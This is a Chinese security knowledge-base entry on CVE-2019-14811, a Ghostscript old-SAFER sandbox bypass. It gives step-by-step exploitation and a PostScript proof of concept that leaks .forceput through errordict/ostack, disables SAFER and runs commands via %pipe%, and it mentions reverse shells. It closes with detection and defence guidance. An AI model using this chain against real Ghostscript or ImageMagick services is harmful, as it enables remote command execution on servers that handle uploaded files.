---
id: binary-pwn-sandbox-escape-ghostscript-oldsafer-forceput-errordict-ostack-leak-pipe-rce
title: Ghostscript 旧 SAFER 逻辑绕过（CVE-2019-14811）：errordict 错误栈泄漏 executeonly 过程中的 .forceput，重置 userparams 后 %pipe% 执行命令
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: ghostscript-oldsafer-forceput-errordict-ostack-leak-pipe
tags:
- ghostscript
- postscript
- sandbox-escape
- safer
- forceput
- errordict
- executeonly
- pipe
- rce
- cve-2019-14811
cve:
- CVE-2019-14811
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1265
  verified_at: '2026-12-14T18:37:18+08:00'
  notes: 已对照原文核对：%pipe% 文件/命令原语、旧 SAFER(.locksafe/.locksafe_userparams/LockFilePermissions)、errordict /typecheck 改写与 $error/ostack 泄漏 .forceput、.pdfdsc 第 25 元素 .pdf_hook_DSC_Creator 与 1 index 2 get 8 get 取 .forceput、forceput 重置 userparams、9.28 新 SAFER(.lockfileaccess/.addcontrolpath/.activatepathcontrol) 对比均与原文一致；原文未给出 CVE-2019-14811 明确版本区间，affected_versions 保持为空；未在本机复跑 PostScript PoC。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-ghostscript-oldsafer-forceput-errordict-ostack-leak-pipe-rce/
draft: false
kb_aliases:
- Ghostscript SAFER 绕过
- .forceput 泄漏
- errordict ostack 取 forceput
- CVE-2019-14811
- .pdf_hook_DSC_Creator
- PostScript %pipe% 命令执行
---

## 一句话结论

Ghostscript 的旧 SAFER（`-dOLDSAFER`，9.28 之前的实现）把文件访问控制放在 PostScript 的 `userparams` 字典里；虽然 `.forceput` 不暴露给用户，但内置过程（如 `.pdf_hook_DSC_Creator`）的 `executeonly` 分支里存在 `.forceput` 调用。通过修改 `errordict` 的 `/typecheck` 处理器、在特定位置触发两次错误并转储操作数栈，可从过程数组中取出 `.forceput`；再用它把 `systemdict /SAFER`、`LockFilePermissions` 与三个 `PermitFile*` 改回全放行，`save restore` 后即可用 `(%pipe%cmd) (r) file` 以解释器进程权限执行系统命令（CVE-2019-14811）。

## 原理

- **PostScript 的文件能力**：`(filename) (r) file` 打开文件、`readstring` 读取、`filenameforall` 列目录；Ghostscript 额外支持 `%pipe%command` 设备，打开即 `popen`，在 Unix 上等价命令执行（`(%pipe%id) (r) file ...` 回显 `uid=0(root)`）。
- **旧 SAFER 的实现**：`-dSAFER` 走 `Resource/Init/gs_init.ps` 的 `.locksafe` → `.locksafe_userparams`，用 `userparams` 的 `PermitFileReading/PermitFileWriting/PermitFileControl` 三个路径数组限制访问，并用 `LockFilePermissions true` 锁住这三个参数；`setpagedevice` 的 `LockSafetyParams` 防止设备被改写。
- **forceput 的权限**：`.forceput` 等价于 `put`，但对只读字典、`systemdict`、当前 save level 为 0 等场景同样生效；它只应出现在初始化代码的 `executeonly` 过程中，正常脚本无法直接调用。
- **泄漏路径**：过程在栈上以数组形式展开，`executeonly` 只禁止读写代码块本身；`errordict` 的错误处理器可以被用户改写，错误发生时 `$error /ostack` 保存了出错瞬间的操作数栈。把 `errordict /typecheck` 改成计数/打印处理器，调用含 `.forceput` 的内置过程并在指定位置触发 `/typecheck`，就能在处理器里读到栈上的过程数组，再用下标取出 `.forceput`。
- **CVE-2019-14811 实例**：`.pdfdsc` 过程数组的第 25 个元素是 `.pdf_hook_DSC_Creator`（`systemdict /.pdfdsc get 24 get`）；以 `null` 调用它，第一次 `/typecheck` 发生在 `/Creator .knownget`，第二次发生在 `(PScript5.dll) search`；第二次错误时操作数栈上的过程片段包含 `--.forceput--`，按 `1 index 2 get 8 get` 取出。
- **关闭 SAFER**：拿到 `.forceput` 后改写 `systemdict /SAFER false`、`userparams /LockFilePermissions false`、三个 `PermitFile*` 为 `[(*)]`，`save restore` 让改动生效，旧 SAFER 的文件访问控制即失效。
- **新旧 SAFER 分界**：9.28 起 SAFER 改为新实现（`-dSAFER` 即新实现，旧实现改叫 `-dOLDSAFER`），用 `.lockfileaccess`/`.addcontrolpath` 把路径写入 C 层全局 `path_control_active` 与 `permit_reading/writing/control`，`.activatepathcontrol` 后任何 `.addcontrolpath` 调用都会 Fatal error 并退出解释器，逻辑层无法再通过改 `userparams` 放行。
- **为什么成立**：安全边界依赖“用户拿不到 `.forceput`”，但 `executeonly` 只防读写、不防通过错误栈泄露已展开的过程数组；只要任一可触发分支中存在未被保护严密的 `.forceput`，就能从语言层恢复它。

## 触发条件

- 目标 Ghostscript 使用旧 SAFER（9.28 之前的 `-dSAFER`，或显式 `-dOLDSAFER`），且攻击者能让 Ghostscript 解析 PostScript（上传 PS/EPS/PDF 经 ImageMagick/打印服务等委托调用）。
- 目标版本的内置过程中存在可访问的 `.forceput` 分支（如 `.pdf_hook_DSC_Creator`）。
- 允许修改 `errordict` 中的原生错误处理器（旧版本未禁止）。
- `%pipe%` 设备可用（Unix 上的 popen；`LockFilePermissions` 关闭后不再返回 `invalidaccess`）。

## 利用步骤

1. 确认文件/命令原语：提交 `(%pipe%id) (r) file 65536 string readstring == ==`，若回显 `uid=...` 说明未开 SAFER 或已绕过。
2. 开启 SAFER 时先找 `.forceput`：从 `.pdfdsc` 取 `.pdf_hook_DSC_Creator`：`systemdict /.pdfdsc get 24 get`。
3. 改写 `errordict /typecheck` 为计数处理器（第一次错误打印一项、第二次打印两项），用于观察 `$error /ostack` 中展开的过程数组。
4. 以 `null` 调用取出的 `.pdf_hook_DSC_Creator`，在第二次 `/typecheck`（`(PScript5.dll) search` 处）从栈上过程片段取 `.forceput`（示例偏移 `1 index 2 get 8 get`，随版本/结构可能不同）。
5. 用 `.forceput` 关闭 SAFER：`systemdict /SAFER false .forceput`、`userparams /LockFilePermissions false .forceput`、三个 `PermitFile*` 设为 `[(*)] .forceput`，然后 `save restore`。
6. 再次执行 `(%pipe%cmd) (r) file ...` 获得命令执行；后续可读任意文件、反弹 shell 或写文件。
7. 若目标为新 SAFER（9.28+）：调用 `[ (/tmp) ] {/PermitFileWriting exch .addcontrolpath} forall`，若解释器直接 Fatal 退出则说明新机制生效，本逻辑链不适用，需转向内存破坏类绕过。

## PoC

```postscript
% 1) 观察/改写 typecheck 错误处理器
/typecheckcount 0 def
errordict /typecheck {
  /typecheckcount typecheckcount 1 add def
  typecheckcount 1 eq { == } if
  typecheckcount 2 eq { == == } if
} put

% 2) 取出含 .forceput 的内置过程并触发两次 typecheck
systemdict /.pdfdsc get 24 get   % .pdf_hook_DSC_Creator
null                             % 调用参数
% ... 在第二次 typecheck 的 ostack 中取 .forceput（示例：1 index 2 get 8 get）

% 3) 用 .forceput 关闭旧 SAFER
systemdict /SAFER false .forceput
userparams /LockFilePermissions false .forceput
userparams /PermitFileControl [(*)] .forceput
userparams /PermitFileWriting [(*)] .forceput
userparams /PermitFileReading [(*)] .forceput
save restore

% 4) 命令执行
(%pipe%id) (r) file 65536 string readstring == ==
```

不同版本的 `.pdfdsc` 元素下标与过程内部偏移可能变化，需要按目标版本的 `gs_init.ps`/`.pdfdsc` 结构重新定位 `.forceput`。

## 变体与关联

- 变体：任何内置过程中未被 `executeonly` 完全保护的 `.forceput` 分支都可作为泄漏源；Taviso 的多个 issue 即通过不同过程与错误类型反复绕过官方补丁。
- 变体：错误类型可换成 `/typecheck`、`/rangecheck`、`/undefined` 等；转储方式可用 `$error /ostack get ==` 或自定义处理器打印。
- 关联：[[binary-pwn-sandbox-escape-ghostscript-cve-2017-8291-eqproc-type-confusion-safer-bypass]]、[[binary-pwn-sandbox-escape-ghostscript-cve-2020-15900-rsearch-underflow-sandbox-disable]]、[[binary-pwn-sandbox-escape-ghostscript-bcpe-filter-offbyone-arbitrary-write-pipe-rce]]（新 SAFER 下改为内存破坏清零 `path_control_active`）。
- 关联：[[web-generic-file-upload-ghostscript-ps-pipe-command-execution]]（上传伪装图片/PDF 触发 ImageMagick 委托 Ghostscript 的入口）。
- 边界：新 SAFER（9.28+）下 `userparams` 不再是访问控制载体，本链失效；`%pipe%` 在非 Unix 或禁用 popen 的构建上不可用；目标禁用 PS/EPS/PDF 委托解析时无法投递。

## 检测与防御

- 检测：PostScript 输入中出现 `.forceput`、`errordict`、`/typecheck`、`.pdf_hook_DSC_Creator`、`%pipe%`、`userparams` 等特征；Ghostscript 进程派生 shell/命令；ImageMagick 委托调用日志。
- 防御：升级到启用新 SAFER 的 Ghostscript（9.28+ 并打全补丁）；ImageMagick 用 `policy.xml` 同时封禁 `{ps,pdf,xps}` 及 EPS/EPI/EPT 等变体（`identify -list format` 逐一核对），或禁用 Ghostscript 委托；服务以低权限运行并限制出站；监控 `%pipe%` 与异常 PostScript 关键字。
